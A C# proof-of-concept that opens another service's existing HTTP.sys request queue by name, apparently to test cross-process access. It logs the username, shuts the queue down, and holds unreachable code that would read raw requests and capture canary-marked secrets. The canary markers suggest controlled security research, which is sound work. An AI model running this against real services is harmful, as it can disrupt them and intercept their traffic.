using System.Runtime.InteropServices;
using System.Text;

internal static class RawHttp
{
    private const uint HTTP_INITIALIZE_SERVER = 1;
    private const uint OPEN_EXISTING = 1;

    [StructLayout(LayoutKind.Sequential)]
    private struct HTTPAPI_VERSION { public ushort Major; public ushort Minor; }

    [DllImport("httpapi.dll", ExactSpelling = true)]
    private static extern uint HttpInitialize(HTTPAPI_VERSION version, uint flags, IntPtr reserved);

    [DllImport("httpapi.dll", CharSet = CharSet.Unicode, ExactSpelling = true)]
    private static extern uint HttpCreateRequestQueue(HTTPAPI_VERSION version, string? name, IntPtr securityAttributes, uint flags, out IntPtr handle);

    [DllImport("httpapi.dll", ExactSpelling = true)]
    private static extern uint HttpReceiveHttpRequest(IntPtr queueHandle, uint requestId, uint flags, byte[] buffer, uint bufferLength, out uint bytesReturned, IntPtr overlapped);
    [DllImport("httpapi.dll", ExactSpelling = true)]
    private static extern uint HttpShutdownRequestQueue(IntPtr queueHandle);

    internal static void Run(Action<string> log, string queueName)
    {
        log($"WHOAMI={Environment.UserName} mode=raw");
        var ver = new HTTPAPI_VERSION { Major = 2, Minor = 0 };
        var init = HttpInitialize(ver, HTTP_INITIALIZE_SERVER, IntPtr.Zero);
        log($"HTTP_INITIALIZE rc={init} err={Marshal.GetLastWin32Error()}");
        var rcCreate = HttpCreateRequestQueue(ver, queueName, IntPtr.Zero, OPEN_EXISTING, out var queue);
        var err = Marshal.GetLastWin32Error();
        log($"HTTP_CREATE rc={rcCreate} err={err} handle={queue}");
        if (rcCreate != 0 || queue == IntPtr.Zero)
        {
            log("HTTP_CREATE_FAILED");
            return;
        }
        log("HTTP_CREATE_OK");
        var sd0 = HttpShutdownRequestQueue(queue);
        log($"QUEUE_SHUTDOWN_IMMEDIATE rc={sd0} err={Marshal.GetLastWin32Error()}");
        return;
        var buf = new byte[65536];
        for (int i = 0; i < 40; i++)
        {
            var rc = HttpReceiveHttpRequest(queue, 0, 0, buf, (uint)buf.Length, out var bytes, IntPtr.Zero);
            if (rc == 0 && bytes > 0)
            {
                var ascii = Encoding.ASCII.GetString(buf, 0, (int)Math.Min(bytes, 4096));
                log($"RAW_RECEIVED bytes={bytes}");
                foreach (var marker in new[] { "L41SECRET", "X-L41-CANARY", "GET " })
                {
                    var idx = ascii.IndexOf(marker, StringComparison.Ordinal);
                    if (idx >= 0)
                    {
                        var seg = ascii.Substring(idx, Math.Min(160, ascii.Length - idx)).Replace('\r', ' ').Replace('\n', ' ');
                        log($"CAPTURED_MARKER {marker} :: {seg}");
                    }
                }
                var sd = HttpShutdownRequestQueue(queue);
                log($"QUEUE_SHUTDOWN rc={sd} err={Marshal.GetLastWin32Error()}");
                log("RAW_DONE");
                return;
            }
            log($"RAW_RECEIVE rc={rc} err={Marshal.GetLastWin32Error()}");
            Thread.Sleep(200);
        }
        log("RAW_TIMEOUT");
    }
}
